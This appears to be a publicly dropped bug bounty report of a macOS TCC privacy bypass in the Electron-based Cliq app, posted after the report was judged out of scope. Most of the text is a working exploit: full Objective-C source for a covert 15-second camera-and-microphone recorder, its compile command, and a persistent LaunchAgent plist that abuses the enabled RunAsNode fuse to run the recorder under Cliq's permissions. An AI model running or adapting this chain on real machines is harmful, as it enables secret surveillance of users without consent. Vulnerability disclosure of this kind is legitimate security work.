>dropping the 0day because the triager told me this requires physical access and because of that it was out of scope, lol.

Cliq for macOS uses Location Network, Microphone and Screen Acces TCC permissions, all of these are protected by a security mechanism "TCC" on macOS. A process that has no TCC permissions should not be able to inject code inside app's (like Cliq) processes and inherit all TCC permissions given to the app.

run this command to check the enabled fuses:

```
kunpeeks@mac ~ % npx @electron/fuses read --app /Applications/Cliq.app 
Analyzing app: Cliq.app
Fuse Version: v1
  RunAsNode is Enabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Enabled
  EnableNodeCliInspectArguments is Enabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
  GrantFileProtocolExtraPrivileges is Enabled
```

the dangerous node fuses `RunAsNode`, `EnableNodeOptionsEnvironmentVariable` and `EnableNodeCliInspectArguments`should be flipped (disabled) on macOS.

## Steps To Reproduce:

1. Compile the following script with this command, this proof-of-concept take a screenshot without triggering a TCC prompt.

compile command:
```
gcc -framework Foundation -framework AVFoundation videocapture.m -o videocapture
```

```c
#import <AVFoundation/AVFoundation.h>

@interface VideoSnap : NSObject <AVCaptureFileOutputRecordingDelegate>
@property (strong, nonatomic) AVCaptureMovieFileOutput *videoFileOutput;
@property (strong, nonatomic) AVCaptureSession *session;
-(void)record;
@end

@implementation VideoSnap

-(void)record {
    // Grab video and audio devices
    AVCaptureDevice *videoDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    AVCaptureDevice *audioDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeAudio];

    // Init session
    self.session = [[AVCaptureSession alloc] init];

    // Init inputs
    AVCaptureDeviceInput *videoInput = [AVCaptureDeviceInput deviceInputWithDevice:videoDevice error:nil];
    AVCaptureDeviceInput *audioInput = [AVCaptureDeviceInput deviceInputWithDevice:audioDevice error:nil];

    // Init output
    self.videoFileOutput = [[AVCaptureMovieFileOutput alloc] init];

    // Add to session
    [self.session addInput:audioInput];
    [self.session addInput:videoInput];
    [self.session addOutput:self.videoFileOutput];

    // Start recording
    [self.session startRunning];
    [self.videoFileOutput startRecordingToOutputFileURL:[NSURL fileURLWithPath:@"/tmp/spycam.mov"]
                                      recordingDelegate:self];

    // Stop after 15 seconds
    [NSTimer scheduledTimerWithTimeInterval:15 target:self selector:@selector(stopRecording:) userInfo:nil repeats:NO];
}

-(void)stopRecording:(int)sigNum {
    [self.videoFileOutput stopRecording];
}

-(void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
fromConnections:(NSArray *)connections
error:(NSError *)error {
    [self.session stopRunning];
    exit(0);
}

@end

int main(int argc, const char * argv[]) {
    VideoSnap* vs = [[VideoSnap alloc] init];
    [vs record];
    [[NSRunLoop currentRunLoop] run];
}
```


2. create a `LaunchAgents` file as `~/Library/LaunchAgents/com.cliq.tcc.bypass.plist`, if `~/Library/LaunchAgents` doesn't exist, create one by `mkdir -p ~/Library/LaunchAgents`.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>com.cliq.tcc.bypass</string>
  <key>ProgramArguments</key>
  <array>
    <string>/Applications/Cliq.app/Contents/MacOS/Cliq</string>
    <string>-e</string>
    <string>require('child_process').exec('/Users/kunpeeks/videocapture')</string>
  </array>
  <key>EnvironmentVariables</key>
  <dict>
    <key>ELECTRON_RUN_AS_NODE</key>
    <string>true</string>
  </dict>
  <key>RunAtLoad</key>
  <true/>
</dict>
</plist>
```

3. run the command to execute it:
```
launchctl load ~/Library/LaunchAgents/com.cliq.tcc.bypass.plist
```

## Supporting Material/References:

Some references on similar macOS TCC bypass vulnerabilities:

1. [Telegram TCC bypass](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) [CVE-2023-26818](https://nvd.nist.gov/vuln/detail/CVE-2023-26818) (same impact)
2. [Rocket.chat TCC bypass](https://pentraze.com/es/vulnerability-reports/cve-2024-8270/) CVE-2024-8270

## Impact

TCC bypass is a form of local privilege escalation on macOS, not even root can access TCC protected assets. More specifically a local attacker can have access to Network, Microphone and Screen Access without a TCC prompt (user-intent).
